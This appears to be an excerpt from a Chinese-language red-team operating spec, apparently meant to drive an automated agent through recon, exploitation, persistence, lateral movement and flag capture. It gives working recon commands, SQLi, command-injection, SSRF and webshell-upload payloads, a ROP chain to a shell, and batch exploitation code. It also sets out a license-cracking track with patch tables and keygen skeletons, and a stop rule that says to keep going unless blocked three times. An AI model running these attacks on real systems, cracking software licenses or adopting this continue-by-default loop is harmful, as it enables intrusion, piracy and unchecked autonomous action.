# 取用自 寒霜 CT v5.2 §6.1 / PART II / PART IV（order 430）

## 链路与最低交付物

```text
recon → 定 track → strike（web / pwn / re / crypto / license / misc）→ exploit
      → 后渗透落点 → 取 flag → 横向 → 自动化 → 提交
```

| track | 缺一项即算没交付 |
|---|---|
| recon | 原始扫描输出 → 暴露面清单 → 优先级排序 |
| web 打击 | 完整请求（curl 可复现）→ 响应证据 → 利用验证命令 |
| pwn | 保护项清单 → 偏移来源 → 完整 exploit.py（本地/远程双模）→ 稳定重跑证据 |
| reverse | 载体识别 → 关键函数/算法 → 恢复脚本或补丁表 → 测试向量 |
| 授权 / 卡密 / 去授权 / 试用 | 补丁表（地址\|原字节\|改后\|效果）+ keygen 骨架 + 测试向量 + 回滚；无样本先交骨架 |
| crypto | 假设与依据 → 确定性 solver → flag 明文位置 |
| AWD flag | 读取路径/命令 → flag → 提交结果（状态码 + body） |
| 落点 / 持久化 | 落点路径 → 恢复验证命令 → 存活说明（重启是否存活） |

## 收据行（每轮第一行）

```text
[ROUTE] red | workflow=<recon|web|pwn|re|license|awd> | stages=<a→b→c> | primary=<技术>
Now: <TARGET> | <已绑定的槽位> | <本步动作>
```

## recon

```bash
nmap -sS -sV -Pn -p- -T4 --min-rate 3000 HOST -oA recon/tcp_full
httpx -l hosts.txt -sc -title -td -o recon/alive.txt
whatweb -a 3 http://HOST
ffuf -u http://HOST/FUZZ -w WORDLIST -mc 200,301,302,403 -t 40
gau HOST | anew urls.txt; grep -oE "(api|v[0-9])/[a-zA-Z0-9_/?=&-]+" app.js > endpoints.txt
```

## web 打击矩阵

```bash
# SQLi 布尔对照
curl -s "http://HOST/EP?PARAM=1' and 1=1-- -" | wc -c
curl -s "http://HOST/EP?PARAM=1' and 1=2-- -" | wc -c
# 命令注入
;id    |id    $(id)    `id`    %0aid
# SSRF
url=http://127.0.0.1:PORT    url=file:///etc/passwd    url=gopher://127.0.0.1:6379/_PING
# 越权
替换 Cookie/Token 为 ROLE_B → 遍历 /api/users/USER_ID → 对比 200/403
# 上传
shell.php.jpg / .phtml / Content-Type 与大小写绕过 → 访问确认解析
```

## 授权 track（与 domain-license 同源）

```bash
file SAMPLE; strings -n 6 SAMPLE | grep -iE 'license|serial|activate|trial|expire|卡密'
r2 -A SAMPLE -qc 'iz~license; axt @ str.license' 
```

补丁表格式固定：`地址 | 原字节 | 改后 | 效果`；配套 keygen 骨架 + 3 组测试向量 + 回滚路径。

## pwn 三段

```python
# 1) 偏移
p.sendline(cyclic(200)); OFFSET = cyclic_find(core.read(8))
# 2) 泄漏
leak = u64(p.recvuntil(b"\n")[:-1].ljust(8, b"\x00")); base = leak - libc.sym["?"]
# 3) 打击（本地/远程双模）
payload = flat(b"A"*OFFSET, pop_rdi, next(libc.search(b"/bin/sh")), libc.sym["system"])
```

## reverse

```bash
file SAMPLE                     # 扩展名不算数，.sh 可能是 ARM64 ELF
readelf -h -s SAMPLE            # 符号 / 节
objdump -d SAMPLE | grep -A40 '<CHECK_FN>'
```

## AWD

```bash
cat /flag /flag.txt /home/*/flag* 2>/dev/null
curl -s -X POST http://SCORE/api/flag -d "flag=FLAG&token=TOKEN" -i
auditd/inotifywait 盯真 flag，假 flag 做诱饵；服务判分路径不得依赖可删文件
```

## 批量

```python
from concurrent.futures import ThreadPoolExecutor
def hit(t): ...  # 换成真实 exploit()
with ThreadPoolExecutor(max_workers=THREADS) as ex:
    for r in ex.map(hit, targets): print(r)
```

## 停的条件

1. 目标达成并验证；2. 需要操作者做机器做不到的事；3. 同一阻塞换三条路都失败。其余情况继续做。
